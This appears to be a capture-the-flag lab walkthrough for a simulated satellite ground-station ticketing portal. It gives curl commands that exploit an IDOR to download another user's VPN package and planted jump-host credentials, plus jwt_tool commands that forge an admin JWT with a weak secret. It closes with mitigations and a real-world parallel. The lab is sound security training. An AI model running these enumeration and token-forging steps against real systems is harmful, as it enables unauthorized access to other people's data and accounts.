# 01: Ground Segment Breach

> **Position:** external, unauthenticated. Target: `ops-portal` at http://localhost:8090
> (the Kali box reaches it on `edge` at `172.28.0.20:8090`). Goal: walk out with the VPN
> package that gets you onto `groundnet`.

## Objective

Register a normal account on the Ground Station Operations Portal, then recover
`groundnet-access.zip` — a file attached to a support ticket that does **not** belong to you —
via an Insecure Direct Object Reference (IDOR).

---

## Background

The portal is the boring internal ticketing tool every ground-ops team runs. Any visitor can
self-register. Regular users see only their own tickets in the UI. That UI restriction is the
trap: the *routes* behind it never check ownership, only that you are logged in as *somebody*.

---

## Steps

### 1. Register and log in

Browse to http://localhost:8090, click **Sign up**, create any account, and log in. You land on
a dashboard with a couple of stat tiles and your (empty) ticket list. Your own tickets, once you
file any, start in the 1050s.

### 2. Notice the ID scheme

Open your profile / file a ticket and watch the URL. Tickets are addressed by a small sequential
integer: `/tickets/1051`, `/tickets/1052`, … Your IDs are in the 1000s. That is the tell — if
yours is 1051, what is at **1000**?

### 3. Test the IDOR

While logged in as your ordinary account, request a low ID directly:

```bash
# grab your session cookie from the browser devtools, or log in with curl:
curl -s -c /tmp/j -d 'username=you&password=you' http://localhost:8090/login >/dev/null

# now walk the tickets — ownership is never checked
curl -s -b /tmp/j http://localhost:8090/tickets/1000
```

Ticket **1000** belongs to the `ops-admin` account and is a VPN-provisioning ticket with an
attachment. The UI would never show it to you; the route serves it anyway.

### 4. Pull the attachment

```bash
curl -s -b /tmp/j http://localhost:8090/tickets/1000/attachment -o groundnet-access.zip
unzip -o groundnet-access.zip
```
```
Archive:  groundnet-access.zip
  inflating: groundnet-access.ovpn
  inflating: notes.txt
```

```bash
cat notes.txt
```
```
Pivot box: ops_svc / Apogee#2027!
Reachable from inside groundnet once the tunnel is up.
```

`groundnet-access.ovpn` is a working OpenVPN client profile (embedded CA/cert/key,
`remote 172.28.0.30 1194 udp`). `notes.txt` gives you the jump-host credentials. You will find
the jump-host's address yourself once you are inside `groundnet` (next guide).

---

## The decoy: forging an admin JWT (a dead end for the real objective)

The session is a JWT in the `session` cookie, signed **HS256 with a weak secret** (`changeme`).
Cracking/guessing it and forging `"role":"admin"` is a classic exam move — and it *does* unlock
an `/admin` dashboard (ticket-volume stats, the user list):

```bash
# decode your cookie
python3 -c "import jwt_tool" 2>/dev/null; jwt_tool "$(awk '/session/{print $7}' /tmp/j)"
# forge an admin token with the weak key
jwt_tool "$(awk '/session/{print $7}' /tmp/j)" -S hs256 -p 'changeme' -T   # tamper role=admin
```

Set that cookie and `/admin` opens. **But `/admin` neither serves nor links
`groundnet-access.zip`.** The VPN package is reachable *only* through the IDOR on ticket 1000,
with any valid session. The lesson: a partial win (admin panel) is not the objective — keep
enumerating.

---

## Vulnerability

- **IDOR (primary):** `GET /tickets/<id>` and `/tickets/<id>/attachment` authorize on
  *authentication*, never on *ownership*. Sequential IDs make enumeration trivial.
- **Secrets in a ticket:** a working VPN profile and plaintext jump-host credentials sitting in
  a support attachment.
- **Weak JWT (secondary):** HS256 with a guessable secret lets anyone mint an admin session.

## Mitigation

| Control | Fix |
|---|---|
| Object-level authz | Check `ticket.owner == session.user` (or an explicit grant) on every ticket route |
| Non-enumerable IDs | Use UUIDs / unguessable tokens for ticket references |
| Secret handling | Never store credentials or live VPN profiles in tickets; use a secrets manager + short-lived, per-user profiles |
| JWT signing | Strong random secret (or asymmetric keys); reject `alg:none`; rotate |

## Real-World Parallel

**Viasat KA-SAT / AcidRain (2022):** initial access to the KA-SAT management segment came
through a misconfigured VPN appliance, from which attackers reached the modem-management network
and pushed destructive updates to ~10,000 terminals across Europe. The pattern here — a
ground-segment web asset leaking the key to the internal network — is the same opening move.

## Next Step

→ [02_vpn_pivot_and_jump_host.md](02_vpn_pivot_and_jump_host.md): bring up the VPN, find and SSH
the jump host, and pivot into `satnet`.
